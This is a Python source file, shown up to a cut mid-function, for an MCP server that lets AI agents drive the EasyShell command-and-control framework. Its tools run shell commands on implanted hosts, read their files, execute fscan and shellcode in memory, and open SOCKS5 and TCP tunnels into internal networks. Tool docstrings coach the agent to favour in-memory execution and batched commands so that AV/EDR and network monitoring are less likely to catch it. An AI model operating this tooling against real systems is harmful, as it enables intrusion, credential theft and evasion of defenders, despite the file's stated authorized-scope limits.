# ============================================================
# EasyShell MCP Server — 基于 easyshell_server 源码与 Web 前端逆向
#
# API 前缀: /prod-api/api
# 认证: Authorization2: Bearer <JWT>
# 可选: Authorization: Basic base64(user:pass)（登录与 Basic 开启时）
# 载荷: AES-256-GCM + RSA-OAEP(SHA-256) 封装（与 easyshell_web 一致）
#
# 环境变量:
#   EASYSHELL_URL      TeamServer 地址，如 http://127.0.0.1:8080
#   EASYSHELL_TOKEN    JWT（easyshell_config.py 登录后写入）
#   EASYSHELL_BASICAUTH 可选 Basic 头
# ============================================================

from __future__ import annotations

import asyncio
import base64
import ipaddress
import json
import logging
import os
import random
import re
import shutil
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Any, Optional

import httpx

# mcp SDK 1.x（FastMCP）与 2.x（MCPServer，fastmcp 模块改成抛错）都从兼容层取，
# 见 mcp_compat.py。直连 `mcp.server.fastmcp` 在 2.x 下会 ModuleNotFoundError。
from mcp_compat import FastMCP

from easyshell_api import EasyShellAPI, client_from_env
from webshell_api import WebShellAPI
from webshell_api import client_from_env as webshell_client_from_env
from webshell_tools import register_webshell_tools

mcp = FastMCP("easyshell-c2", log_level="INFO")
logger = logging.getLogger("easyshell-mcp")

# MCP 工具说明前置的「使用边界」。AI 常把 EasyShell 当 ssh / nc / curl / 扫描器之类的
# 通用连接工具调用；这里给所有工具加一行硬口径，并对最容易被误用的工具展开说明，
# 让模型在选工具时就能区分「后渗透 C2 固化」与「正常侦察 / 发包 / 远程交互」。
_EASYSHELL_SCOPE_LINE = (
    "【后渗透 C2 / WebShell 工具｜不是通用连接工具】只有已取得真实控制权或已有在线会话后才可使用；"
    "开局侦察、Web/API 请求、PWN 远端交互、常规连接一律用原生工具。"
)
_EASYSHELL_SCOPE_DETAIL = (
    "【使用边界｜先读】\n"
    "1. 本工具属于后渗透 C2 / WebShell 管理通道，不是 ssh / nc / telnet / curl / 浏览器 / 端口扫描器的替代品，"
    "也不是用来“测试目标能不能连上”的连接器。\n"
    "2. 只有已通过正常漏洞链路取得真实控制权（命令执行 / 主机权限 / 应用或数据库权限，"
    "或已提交并通过测试的真实 WebShell），且确有后渗透需要时才使用：固化会话、内存执行 / 插件、"
    "凭据与敏感数据取证、SOCKS/TCP 隧道横向、必要截图。\n"
    "3. 开局侦察、首轮打点、Web/API 探测、PWN 远端交互、Crypto / Reverse / 源码审计求解不要调用本组工具；"
    "HTTP 请求用 http_send / curl，通用命令或脚本用 exec / execute-python-script，PWN 远程用 pwntools。\n"
    "4. 会话类工具必须使用 easyshell_list_clients 返回的真实在线 UID（或 webshell_connect 返回的真实 session_id）；"
    "没有在线会话时先通过正常入口建立控制权，不要拿主机名 / IP 当 UID，不要编造 UID，不要反复上线、建监听或重连试探。\n"
    "5. 只操作项目 / 题目授权范围；达成目标立即停止后渗透动作，不保留无关监听 / 隧道。"
)
_EASYSHELL_SCOPE_DETAIL_TOOLS = {
    "project_overview", "easyshell_server_info", "easyshell_diagnose",
    "easyshell_list_clients", "easyshell_get_client", "easyshell_exec_cmd", "easyshell_batch_exec",
    "easyshell_start_socks5", "easyshell_stop_socks5", "easyshell_start_stcp_tunnel",
    "easyshell_start_http_tunnel", "easyshell_start_tcp_tunnel", "easyshell_start_backward_tunnel",
    "easyshell_list_tunnels", "easyshell_tunnel_probe", "easyshell_tunnel_test", "easyshell_tunnel_curl",
    "easyshell_send_http", "easyshell_forward_connect", "easyshell_list_listeners", "easyshell_add_listener",
    "easyshell_oneclick_command", "easyshell_gen_payload", "easyshell_gen_shellcode",
    "easyshell_start_webdelivery", "easyshell_cascade_plan", "easyshell_cascade_options",
    "easyshell_cascade_deliver", "easyshell_cascade_bridge", "easyshell_cascade_verify",
    "easyshell_memory_exec", "easyshell_execute_plugin", "easyshell_list_plugins",
    "webshell_list_targets", "webshell_add_target", "webshell_test_target", "webshell_connect",
    "webshell_exec", "webshell_start_socks", "webshell_stop_socks", "webshell_list_proxies",
    "webshell_generate_loader",
}
_original_mcp_tool = mcp.tool


def _mcp_tool_with_scope_notice(*args, **kwargs):
    decorator = _original_mcp_tool(*args, **kwargs)

    def _register(fn):
        name = getattr(fn, "__name__", "")
        prefix = _EASYSHELL_SCOPE_LINE
        if name in _EASYSHELL_SCOPE_DETAIL_TOOLS:
            prefix += "\n\n" + _EASYSHELL_SCOPE_DETAIL
        doc = (fn.__doc__ or "").strip()
        if not doc.startswith("【后渗透"):
            fn.__doc__ = prefix + ("\n\n" + doc if doc else "")
        return decorator(fn)

    return _register


mcp.tool = _mcp_tool_with_scope_notice

_api: Optional[EasyShellAPI] = None
_ws_api: Optional[WebShellAPI] = None
_tunnels: dict[str, dict] = {}


def _get_api() -> EasyShellAPI:
    global _api
    if _api is None:
        _api = client_from_env()
    return _api


def _get_ws_api() -> WebShellAPI:
    """WebShell RPC 客户端（原 MoreLian 能力）。

    与 `_get_api()` 共用同一套 base_url + JWT + Session 语义：`auth=_get_api()` 让
    WebShell RPC 复用 EasyShell 的登录态，token 过期时由宿主那层自动重登一次。
    这意味着 MCP 只需要一份配置、一次登录，没有第二条认证链路。
    """
    global _ws_api
    if _ws_api is None:
        _ws_api = webshell_client_from_env(auth=_get_api())
    return _ws_api


def _ok(resp: dict) -> bool:
    return resp.get("status") == 200


def _err(resp: dict) -> str:
    if isinstance(resp.get("data"), str):
        return resp["data"]
    return str(resp.get("error") or resp)


def _online_flag(val: str) -> bool:
    """在线判定：1=在线，3=轮巡休眠中（长连接断但可唤醒，仍算主机在手）。"""
    return str(val).strip() in ("1", "3")


async def _fetch_clients(api: EasyShellAPI) -> list[dict]:
    resp = await api.get("client/clientslist", params={"page": 1, "page_size": 9999})
    if not _ok(resp):
        return []
    return (resp.get("data") or {}).get("list") or []


async def _resolve_uid(api: EasyShellAPI, uid: str) -> str:
    """将 UID 前缀解析为完整 32 位 MD5；list_clients 展示截断时 MCP 调用方可能只传前缀。"""
    uid = uid.strip()
    if not uid:
        return uid
    items = await _fetch_clients(api)
    uids = [str(c.get("Uid", "")).strip() for c in items if c.get("Uid")]
    if uid in uids:
        return uid
    matches = [u for u in uids if u.startswith(uid)]
    if len(matches) == 1:
        return matches[0]
    if len(matches) > 1:
        raise ValueError(f"UID 前缀 {uid!r} 匹配多个客户端: {', '.join(matches)}")
    return uid



async def _op_uid(api: EasyShellAPI, uid: str, wait: float = 40.0) -> str:
    """操作类工具的统一入口：解析 UID，若主机在轮巡休眠则先唤醒并等回连。

    与控制台语义一致：点命令/文件/上传下载不是「排队等下一次轮巡」，而是先把长连接叫回来。
    服务端侧已有 8 秒同步唤醒；这里再等一个轮巡周期，覆盖退避较长或刚休眠的情形。
    """
    resolved = await _resolve_uid(api, (uid or "").strip())
    if not resolved:
        return resolved
    try:
        items = await _fetch_clients(api)
    except Exception:
        return resolved
    row = next((c for c in items if str(c.get("Uid", "")) == resolved), None)
    if row is None:
        return resolved
    if not row.get("Dormant") and _online_flag(row.get("Online", "")):
        return resolved
    try:
        await api.post("client/dormant", json_body={"uid": resolved, "action": "wake"})
    except Exception:
        return resolved
    deadline = time.time() + max(1.0, wait)
    while time.time() < deadline:
        try:
            items = await _fetch_clients(api)
        except Exception:
            items = []
        row = next((c for c in items if str(c.get("Uid", "")) == resolved), None)
        if row is not None and not row.get("Dormant") and _online_flag(row.get("Online", "")):
            return resolved
        await asyncio.sleep(0.5)
    return resolved

async def _fetch_tunnel_route(api: EasyShellAPI, uid: str) -> dict:
    """查询出口 UID 的多级 HOP 路由链（ParentUid 或显式 RouteChain）。"""
    resp = await api.get("socks5/route", params={"uid": uid})
    if not _ok(resp):
        return {}
    data = resp.get("data") or {}
    return data if isinstance(data, dict) else {}


def _format_route_hint(route_data: dict) -> str:
    chain = str(route_data.get("routeChain") or "").strip()
    hops = int(route_data.get("hopCount") or 0)
    if not chain:
        return "路由: 单跳"
    suffix = f" ({hops} 跳)" if hops > 1 else ""
    return f"路由: {chain}{suffix}"


def _tunnel_remark(purpose: str) -> dict:
    """隧道用途 → 请求体字段。

    控制台隧道表要显示「用途/备注」，后端 `POST /socks5/start` 同时认 `Remark`（新键）
    与 `Purpose`（别名）；这里两个都发，避免不同版本后端只认其中一个。
    留空时不发这两个键（由服务端补默认说明）。
    """
    text = (purpose or "").strip()
    if not text:
        return {}
    return {"Remark": text, "Purpose": text}


def _tunnel_purpose_line(purpose: str) -> str:
    text = (purpose or "").strip()
    return f"  用途: {text}" if text else "  用途: （未填写，由服务端补默认说明）"


def _format_upload_job(u: dict) -> str:
    name = str(u.get("fileName") or u.get("FileName") or "?")[:24]
    part = u.get("uploadPart", u.get("UploadPart", 0))
    size = u.get("fileSize") or u.get("FileSize") or "?"
    status = u.get("status") or u.get("State") or "?"
    err = u.get("error") or u.get("Error") or ""
    line = f"  {name:<24} | {part:>3}% | {size:<8} | {status}"
    if err:
        line += f" | {err}"
    return line


async def _wait_upload_dispatch(
    api: EasyShellAPI, uid: str, upload_id: str, *, timeout: float = 600.0
) -> tuple[bool, str]:
    deadline = time.time() + timeout
    while time.time() < deadline:
        resp = await api.get("client/uploads/info", params={"uid": uid})
        if _ok(resp):
            for job in resp.get("data") or []:
                if str(job.get("uploadId", "")) != upload_id:
                    continue
                status = str(job.get("status") or "")
                if status == "done":
                    return True, "done"
                if status == "error":
                    return False, str(job.get("error") or "upload error")
        await asyncio.sleep(2)
    return False, "下发超时（植入体可能离线或 UID 不正确）"


def _parse_headers(text: str) -> dict[str, str]:
    headers: dict[str, str] = {}
    for line in text.strip().splitlines():
        line = line.strip()
        if line and ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip()] = v.strip()
    return headers


# 服务端 listener 参数是 `protocol://connectAddress`，scheme 必须**正好**是监听器
# 类型名（httpapi.isValidListenerType：websocket/tcp/kcp/dns/http-beacon/https-beacon/doh/oss），
# 否则 findBinary 找不到模板，直接 400「未找到匹配的服务端文件」。模型习惯写 ws:// / http://，
# 这里做一次别名归一化，免得每次生成载荷都因为 scheme 写法被打回。
_LISTENER_SCHEME_ALIASES = {
    "ws": "websocket",
    "wss": "websocket",
    "websocket": "websocket",
    "tcp": "tcp",
    "tcp4": "tcp",
    "tcp6": "tcp",
    "udp": "kcp",
    "kcp": "kcp",
    "dns": "dns",
    "doh": "doh",
    "http": "http-beacon",
    "https": "https-beacon",
    "beacon": "http-beacon",
    "http-beacon": "http-beacon",
    "https-beacon": "https-beacon",
    "oss": "oss",
}


def _normalize_listener(raw: str) -> str:
    """把 `ws://h:p` 这类常见写法归一化成服务端认的 `websocket://h:p`。

    没有 `://` 或 scheme 不认识时原样返回（交给服务端给出准确错误，不瞎猜）。
    """
    text = (raw or "").strip()
    if "://" not in text:
        return text
    scheme, rest = text.split("://", 1)
    key = scheme.strip().lower()
    target = _LISTENER_SCHEME_ALIASES.get(key)
    if not target or target == key:
        return text
    return f"{target}://{rest}"


def _normalize_listener_type(raw: str) -> str:
    """监听器类型名归一化（ws→websocket 等），用于 add_listener。"""
    key = (raw or "").strip().lower()
    return _LISTENER_SCHEME_ALIASES.get(key, key)


def _truncate(text: str, limit: int = 12000) -> str:
    if len(text) <= limit:
        return text
    return text[:limit] + f"\n...(截断，共 {len(text)} 字符)"


# ============================================================
# 截屏帮助函数（图片落本地 → 对话内可直接展示）
# ============================================================

def _screenshot_base_dir() -> Path:
    """截图默认保存目录：env EASYSHELL_SCREENSHOT_DIR 优先，否则 MCP 工作目录下 easyshell_screenshots。"""
    env_dir = os.environ.get("EASYSHELL_SCREENSHOT_DIR", "").strip()
    base = Path(env_dir) if env_dir else (Path.cwd() / "easyshell_screenshots")
    base.mkdir(parents=True, exist_ok=True)
    return base


def _sniff_image_ext(data: bytes) -> str:
    """按文件头判断扩展名（PNG/JPEG），兜底 .png。"""
    if data[:3] == b"\xff\xd8\xff":
        return ".jpg"
    if data[:8] == b"\x89PNG\r\n\x1a\n":
        return ".png"
    return ".png"


def _safe_uid_part(uid: str, length: int = 12) -> str:
    return re.sub(r"[^0-9a-zA-Z]", "", uid)[:length] or "client"


def _save_screenshot(data: bytes, *, uid: str, tag: str = "screen") -> Path:
    """按 uid+时间戳写入默认截图目录，返回绝对路径。"""
    name = f"{tag}_{_safe_uid_part(uid)}_{time.strftime('%Y%m%d_%H%M%S')}{_sniff_image_ext(data)}"
    p = _screenshot_base_dir() / name
    p.write_bytes(data)
    return p


def _http_err_text(e: Exception) -> str:
    """从 httpx.HTTPStatusError 中提取服务端 error/message 文案。"""
    resp = getattr(e, "response", None)
    if resp is not None:
        try:
            d = resp.json()
            if isinstance(d, dict):
                for key in ("error", "message", "msg"):
                    val = d.get(key)
                    if val:
                        return str(val)
        except Exception:
            pass
        return f"HTTP {resp.status_code}"
    return str(e)


def _fmt_history_ts(ms) -> str:
    try:
        return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(int(ms) / 1000))
    except Exception:
        return str(ms)


# ============================================================
# MCP Tools
# ============================================================

@mcp.tool()
async def easyshell_server_info() -> str:
    """获取 EasyShell TeamServer 运行信息与能力（GOOS/GOARCH/UPX/SGN）。"""
    api = _get_api()
    try:
        runtime = await api.get("client/server-runtime")
        clients = await api.get("client/clientslist", params={"page": 1, "page_size": 9999})
        listeners = await api.get("listener/list")
    except Exception as e:
        return f"无法连接 {api.base_url}: {e}"

    online = 0
    total = 0
    if _ok(clients):
        lst = (clients.get("data") or {}).get("list") or []
        total = (clients.get("data") or {}).get("total") or len(lst)
        online = sum(1 for c in lst if _online_flag(c.get("Online", "")))

    listener_count = 0
    if _ok(listeners):
        # /listener/list 返回 {list: [...], running, stopped, total}；
        # 旧写法 len(dict) 恒等于 4，于是永远显示「监听器: 4」，与真实数量无关。
        _ldata = listeners.get("data") or {}
        if isinstance(_ldata, dict):
            listener_count = len(_ldata.get("list") or [])
        elif isinstance(_ldata, list):
            listener_count = len(_ldata)

    rt = runtime.get("data") or {}
    lines = [
        "EasyShell TeamServer 运行中",
        f"  URL: {api.base_url}",
        f"  GOOS/GOARCH: {rt.get('goos', '?')}/{rt.get('goarch', '?')}",
        f"  在线植入体: {online}/{total}",
        f"  监听器: {listener_count}",
        f"  UPX 嵌入: {rt.get('upx_embedded', '?')}",
        f"  SGN 可用: {rt.get('sgn_available', '?')}",
    ]
    return "\n".join(lines)


@mcp.tool()
async def project_overview(include_webshell: bool = True) -> str:
    """项目全景：一次调用拿到植入体 / 隧道 / 凭据 / 敏感信息 / 监听器 / WebShell 目标计数 + 下一步工具建议。

    为什么要这个工具：AI 开局通常要连发 5~8 个工具（list_clients / list_tunnels /
    list_credentials / list_sensitive / list_listeners / webshell_list_targets …）才拼出
    「现在手上有什么资产」。服务端把上面这些压成一次 `GET /mcp/project`：计数在宿主进程内
    聚合（WebShell 走进程内调用），所以**本工具只发一次 HTTP，也不再额外打 WebShell RPC**。
    先看全景、再按 hints 钻取细节，能显著减少模型往返与 token 消耗（对齐 Yakit 项目库的资产视图）。

    Args:
        include_webshell: True（默认）=显示 WebShell 目标/分组计数；False=只看 EasyShell 侧资产
            计数

    Returns:
        各资产计数、WebShell 引擎状态、下一步建议工具（hints）。
    """
    api = _get_api()
    try:
        resp = await api.get("mcp/project")
    except Exception as e:  # noqa: BLE001 - 连接失败要给模型看得懂的文案
        return f"查询失败 {api.base_url}: {e}"
    # 后端同时给 code 与 status（都是 200），两个都认，避免中间层改动导致误判失败。
    if not (_ok(resp) or resp.get("code") == 200):
        return f"查询失败: {_err(resp)}"

    data = resp.get("data") or {}
    counts = data.get("counts") or {}
    engine = data.get("engine") or {}
    hints = data.get("hints") or []

    rows = [
        ("植入体总数", counts.get("clientsTotal", 0)),
        ("植入体在线", counts.get("clientsOnline", 0)),
        ("隧道总数", counts.get("tunnels", 0)),
        ("隧道运行中", counts.get("tunnelsRunning", 0)),
        ("凭据", counts.get("credentials", 0)),
        ("敏感信息", counts.get("sensitive", 0)),
        ("截屏", counts.get("screenshots", 0)),
        ("监听器", counts.get("listeners", 0)),
    ]
    if include_webshell:
        rows += [
            ("WebShell 目标", counts.get("webshells", 0)),
            ("WebShell 分组", counts.get("webshellGroups", 0)),
        ]

    lines = ["项目全景", "-" * 34]
    for name, value in rows:
        lines.append("  %-12s %s" % (name, value))
    lines.append(
        "  WebShell 引擎  %s" % ("就绪" if engine.get("ready") else "未就绪")
        + (f"（{engine.get('error')}）" if engine.get("error") else "")
    )

    shown = [h for h in hints if include_webshell or "WebShell" not in str(h)]
    if shown:
        lines.append("下一步:")
        lines += [f"  - {h}" for h in shown]
    return "\n".join(lines)


@mcp.tool()
async def easyshell_list_clients(online_only: bool = True) -> str:
    """列出植入体客户端。

    Args:
        online_only: True=仅在线, False=全部
    """
    api = _get_api()
    resp = await api.get("client/clientslist", params={"page": 1, "page_size": 9999})
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"

    items = (resp.get("data") or {}).get("list") or []
    if online_only:
        items = [c for c in items if _online_flag(c.get("Online", ""))]

    if not items:
        return "没有匹配的客户端"

    lines = ["UID | 主机 | 内网IP | 外网IP | 用户 | 协议 | 在线"]
    lines.append("-" * 110)
    for c in items:
        online = _online_flag(c.get("Online", ""))
        # ~：轮巡休眠中（长连接断但可唤醒，仍是「主机在手」）
        flag = "~" if (online and c.get("Dormant")) else ("+" if online else "-")
        lines.append(
            "  %s %-32s | %-12s | %-15s | %-15s | %-10s | %-8s"
            % (
                flag,
                str(c.get("Uid", "?")),
                str(c.get("Computer", "?"))[:12],
                str(c.get("InternalIP", "?"))[:15],
                str(c.get("ExternalIP", "?"))[:15],
                str(c.get("Username", "?"))[:10],
                str(c.get("Listener", "?"))[:8],
            )
        )
    lines.append(f"共 {len(items)} 条")
    lines.append("图例: + 在线  ~ 轮巡休眠中（可直接下发命令，会自动唤醒并恢复长连接）  - 离线")
    lines.append("提示: 下发命令/上传文件时请使用完整 UID（32 位）；仅前缀时也支持自动解析。")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_exec_cmd(uid: str, command: str, timeout: int = 30) -> str:
    """在植入体上执行 Shell 命令（下发后轮询 shell 缓冲区获取输出）。

    **执行前先自问：有没有现成插件？** 只要 easyshell_list_plugins 里有能完成同一件事的插件
    （尤其 inline-bin 的 fscan/信息收集类），就优先用 easyshell_memory_exec / easyshell_execute_plugin，
    不要用 exec_cmd 一条条拼命令——插件在内存里跑、不落盘、少开进程，流量与进程噪声都小得多，
    也更不容易被 AV/EDR 与流量设备抓到。

    降噪纪律（违反会直接提高掉线与告警概率）：
    - 合并下发：Windows 用 `cmd /c "a&b&c"`，Linux 用 `a; b`，不要为每条信息单发一次；
    - 不要在植入体上跑大网段高并发扫描/爆破（那类工作建 SOCKS5 隧道后在本机慢速做）；
    - 读取优先用 easyshell_read_file / easyshell_search_sensitive（走文件 API，不起 cmd.exe）；
    - 同一个会话里别反复重连、反复建隧道；一次发一条，等返回再发下一条。

    Args:
        uid: 植入体 UID
        command: 命令
        timeout: 最长等待秒数
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)

    # 裸命令（whoami / dir / ipconfig）服务端只认内置动词（shell/cd/ps/pwd/download/
    # screenshot/memory-exec/filecontent/clear），不补 `shell ` 前缀会被当成未知命令丢掉。
    _VERBS = ("shell ", "cd ", "cd", "ps", "pwd", "download ", "screenshot",
              "memory-exec ", "memory_exec ", "filecontent ", "clear")
    cmd = command.strip()
    if cmd and not any(cmd == v.strip() or cmd.startswith(v) for v in _VERBS):
        cmd = "shell " + cmd
    command = cmd

    before = await api.get("client/shell/getshellcontent", params={"uid": uid, "_t": int(time.time() * 1000)})
    base = (before.get("data") or "") if _ok(before) else ""

    resp = await api.post("client/shell/sendcommand", json_body={"uid": uid, "command": command})
    if resp.get("status") not in (200, None) and resp.get("error"):
        return f"下发失败: {_err(resp)}"

    deadline = time.time() + min(timeout, 120)
    last = base
    while time.time() < deadline:
        await asyncio.sleep(1.0)
        cur_resp = await api.get("client/shell/getshellcontent", params={"uid": uid, "_t": int(time.time() * 1000)})
        if not _ok(cur_resp):
            continue
        cur = cur_resp.get("data") or ""
        if cur != last and len(cur) > len(base):
            out = _extract_new_output(base, cur, command)
            if out.strip():
                return out[:12000]
        last = cur

    final = await api.get("client/shell/getshellcontent", params={"uid": uid, "_t": int(time.time() * 1000)})
    if _ok(final):
        out = _extract_new_output(base, final.get("data") or "", command)
        if out.strip():
            return out[:12000]
    return "(超时或无新输出，请增大 timeout 或检查植入体协议/sleep)"


def _extract_new_output(base: str, full: str, command: str) -> str:
    if not full:
        return ""
    if full.startswith(base):
        delta = full[len(base):]
    else:
        delta = full
    delta = delta.strip()
    if not delta:
        return ""
    lines = delta.splitlines()
    cleaned = []
    for ln in lines:
        if ln.strip().startswith("$ " + command.split()[0][:20]):
            continue
        if ln.strip() == "$ " + command.strip():
            continue
        cleaned.append(ln)
    return "\n".join(cleaned).strip() or delta


@mcp.tool()
async def easyshell_list_dir(uid: str, path: str) -> str:
    """列出植入体目录（走 file v2 /client/file/list，不创建 cmd.exe）。

    旧 /client/file/tree 已下线（返回 410 file_api_gone），必须走 v2 分页接口；
    v2 一次最多回一页（limit 上限 2000），大目录按 nextOffset 续拉。

    Args:
        uid: 植入体 UID（完整 32 位，或唯一前缀）
        path: 目录路径，Windows 用正斜杠如 C:/Users
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    try:
        resp = await api.post(
            "client/file/list",
            json_body={
                "uid": uid,
                "dirPath": path,
                "offset": 0,
                "limit": 200,
                "sortKey": "name",
                "sortDir": "asc",
                "forceRefresh": True,
            },
            timeout=130,
        )
    except Exception as e:  # noqa: BLE001 - 502/401 等 HTTP 异常必须原样看到
        return f"列出失败: {e}"
    if not _ok(resp):
        return f"列出失败: {_err(resp)}"
    data = resp.get("data")
    items: list = []
    total = 0
    if isinstance(data, dict):
        items = data.get("entries") or []
        total = data.get("total") or len(items)
    elif isinstance(data, list):
        items = data
    if not items:
        return f"目录为空或不存在: {path}"
    lines = [f"{path} ({len(items)}/{total} 项):", ""]
    for f in items[:200]:
        if isinstance(f, dict):
            name = f.get("name") or "?"
            is_dir = str(f.get("type") or "").upper() == "D"
            size = f.get("size") or f.get("sizeBytes") or 0
            mark = "D" if is_dir else "F"
            lines.append(f"  [{mark}] {name}  {size}  {f.get('modifiedTime') or ''}")
        else:
            lines.append(f"  {f}")
    if isinstance(data, dict) and data.get("truncated"):
        lines.append(f"\n...(目录已截断，total={total}，可加大 limit 或按 nextOffset 续拉)")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_read_file(uid: str, path: str, max_bytes: int = 102400) -> str:
    """读取植入体上的文本文件（走 file v2 /client/file/read，base64 回包）。

    旧 /client/file/filecontent 已下线（410 file_api_gone）；v2 单次最多 64 KiB，
    超出时按 nextOffset 续读。

    Args:
        uid: 植入体 UID
        path: 完整文件路径，如 C:/result.txt
        max_bytes: 最大返回字节（会被服务端夹到 64 KiB）
    """
    api = _get_api()
    try:
        resp = await api.post(
            "client/file/read",
            json_body={
                "uid": uid.strip(),
                "path": path,
                "offset": 0,
                "maxBytes": max(1, min(int(max_bytes), 64 << 10)),
                "preview": True,
            },
            timeout=300,
        )
    except Exception as e:  # noqa: BLE001
        return f"读取失败: {e}"
    if not _ok(resp):
        return f"读取失败: {_err(resp)}"
    data = resp.get("data") or {}
    b64 = data.get("content") or ""
    if not b64:
        return "(空文件)"
    try:
        raw = base64.b64decode(b64)
    except Exception as e:  # noqa: BLE001
        return f"读取失败: base64 解码异常 {e}"
    text = raw.decode("utf-8", errors="replace")
    if data.get("truncated"):
        text += (
            f"\n...(截断，共 {data.get('fileSize')} bytes，"
            f"nextOffset={data.get('nextOffset')})"
        )
    return _truncate(text)


@mcp.tool()
async def easyshell_memory_exec(
    uid: str,
    rel_path: str,
    mode: str = "inline-bin",
    args: str = "",
    os_type: str = "windows",
) -> str:
    """内存执行 Extensions 插件（inline-bin / execute-assembly / inline-execute 等）。

    **这是执行类操作的首选**：能完成同一件事的插件就不要改用 exec_cmd 拼命令。
    插件在植入体内存里跑，不落地文件、少开进程，流量噪声与 AV 特征都远低于"上传 exe 再执行"。
    典型用法：fscan 走 inline-bin（配合单网段/限速参数），信息收集类先跑插件再补少量命令。

    先用 easyshell_list_plugins 看有哪些候选（relPath 就是这里的 rel_path）。

    Args:
        uid: 植入体 UID
        rel_path: Extensions 相对路径，如 easyshell_plugins/tools/fscan.exe
        mode: execute-assembly | inline-bin | shellcode-inject | inline-execute
        args: 参数字符串
        os_type: windows | linux
    """
    api = _get_api()
    resp = await api.post(
        "plugin/memory-exec",
        json_body={
            "uid": uid.strip(),
            "relPath": rel_path,
            "mode": mode,
            "args": args,
            "os": os_type,
        },
    )
    if resp.get("status") == 200:
        return f"已下发内存执行: {mode} {rel_path} args={args}"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_start_socks5(
    uid: str,
    port: int = 0,
    username: str = "",
    password: str = "",
    force: bool = True,
    group_key: str = "",
    purpose: str = "",
    route_chain: str = "",
) -> str:
    """为植入体创建 SOCKS5 隧道（端口开在 TeamServer 上，流量从植入体出口）。

    Args:
        uid: 植入体 UID
        port: 本地端口，0=自动选空闲端口
        username: SOCKS5 用户名（可空）
        password: SOCKS5 密码（可空）
        force: True 时若同 uid 已有隧道则先关闭再建
        group_key: 负载组键；同端口多 implant 填相同值可轮询分担（参考 frp group）
        purpose: 这条隧道的用途，会显示在控制台隧道表里（如「打 10.0.0.0/24 内网」）；
            不填会由服务端补默认说明
        route_chain: 多跳路由链（uid@ip:uid@ip），空=按 ParentUid 自动推断；
            级联/多级级联需要指定非默认出口时才填
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())

    if force:
        lst = await api.get("socks5/list", params={"uid": uid, "page": 1, "page_size": 50})
        if _ok(lst):
            for t in (lst.get("data") or {}).get("list") or []:
                p = str(t.get("Socks5port", ""))
                u = t.get("UserName") or ""
                pw = t.get("Password") or ""
                await api.post("socks5/close", json_body={
                    "uid": uid, "Socks5port": p, "UserName": u, "Password": pw,
                })
                await api.post("socks5/delete", json_body={
                    "uid": uid, "Socks5port": p, "UserName": u, "Password": pw,
                })

    if port <= 0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()

    resp = await api.post("socks5/start", json_body={
        "uid": uid,
        "Socks5port": str(port),
        "UserName": username,
        "Password": password,
        "Type": "socks5",
        "GroupKey": group_key.strip(),
        **({"RouteChain": route_chain.strip()} if route_chain.strip() else {}),
        **_tunnel_remark(purpose),
    })
    if not _ok(resp):
        return f"建隧道失败: {_err(resp)}"

    route_hint = _format_route_hint(await _fetch_tunnel_route(api, uid))
    _tunnels[str(port)] = {
        "uid": uid, "port": port, "created_at": time.time(),
        "group_key": group_key.strip(), "purpose": purpose.strip(),
    }
    auth = ""
    if username:
        auth = f" --proxy-user {username}:{password}"
    gk = f" group={group_key}" if group_key.strip() else ""
    return (
        f"SOCKS5 就绪: curl --socks5 127.0.0.1:{port}{auth} http://目标/{gk}\n"
        f"{_tunnel_purpose_line(purpose)}\n{route_hint}"
    )


@mcp.tool()
async def easyshell_start_stcp_tunnel(
    uid: str,
    local_port: int,
    target_addr: str,
    secret_key: str,
    force: bool = True,
    purpose: str = "",
) -> str:
    """创建 STCP 密钥隧道（TeamServer visitor 端口 + 植入体侧 tcp 转发，植入体无额外协议）。

    Visitor 连接方式：向 TeamServer:port 发送 32 字节 SHA256(secret_key)，随后为到目标的 TCP 流。

    Args:
        uid: 植入体 UID
        local_port: TeamServer visitor 端口，0=自动
        target_addr: 植入体可达的内网目标 host:port
        secret_key: STCP 密钥（至少 8 位）
        force: 同 uid 已有隧道时先关闭
        purpose: 这条隧道的用途，会显示在控制台隧道表里；不填会由服务端补默认说明
    """
    api = _get_api()
    uid = uid.strip()
    if force:
        lst = await api.get("socks5/list", params={"uid": uid, "page": 1, "page_size": 50})
        if _ok(lst):
            for t in (lst.get("data") or {}).get("list") or []:
                p = str(t.get("Socks5port", ""))
                u = t.get("UserName") or ""
                pw = t.get("Password") or ""
                await api.post("socks5/close", json_body={"uid": uid, "Socks5port": p, "UserName": u, "Password": pw})
                await api.post("socks5/delete", json_body={"uid": uid, "Socks5port": p, "UserName": u, "Password": pw})
    if local_port <= 0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("127.0.0.1", 0))
        local_port = s.getsockname()[1]
        s.close()
    resp = await api.post("socks5/start", json_body={
        "uid": uid,
        "Socks5port": str(local_port),
        "UserName": "",
        "Password": "",
        "Type": "forward",
        "TargetAddr": target_addr.strip(),
        "Sk": secret_key.strip(),
        **_tunnel_remark(purpose),
    })
    if _ok(resp):
        return (
            f"STCP 就绪: visitor 连 TeamServer:{local_port}，首包 SHA256(sk) 32B，转发→ {target_addr}\n"
            f"{_tunnel_purpose_line(purpose)}"
        )
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_start_http_tunnel(
    uid: str,
    local_port: int,
    target_addr: str = "",
    username: str = "",
    password: str = "",
    purpose: str = "",
) -> str:
    """创建 HTTP 隧道（仅 TeamServer 解析 HTTP；植入体仍走既有 tcp/socks5 转发）。

    Args:
        uid: 植入体 UID
        local_port: TeamServer 端口，0=自动
        target_addr: 反向模式填内网 Web host:port；留空=HTTP CONNECT 正向代理
        username: CONNECT/SOCKS 认证（可空）
        password: 密码（可空）
        purpose: 这条隧道的用途，会显示在控制台隧道表里；不填会由服务端补默认说明
    """
    api = _get_api()
    if local_port <= 0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("127.0.0.1", 0))
        local_port = s.getsockname()[1]
        s.close()
    body = {
        "uid": uid.strip(),
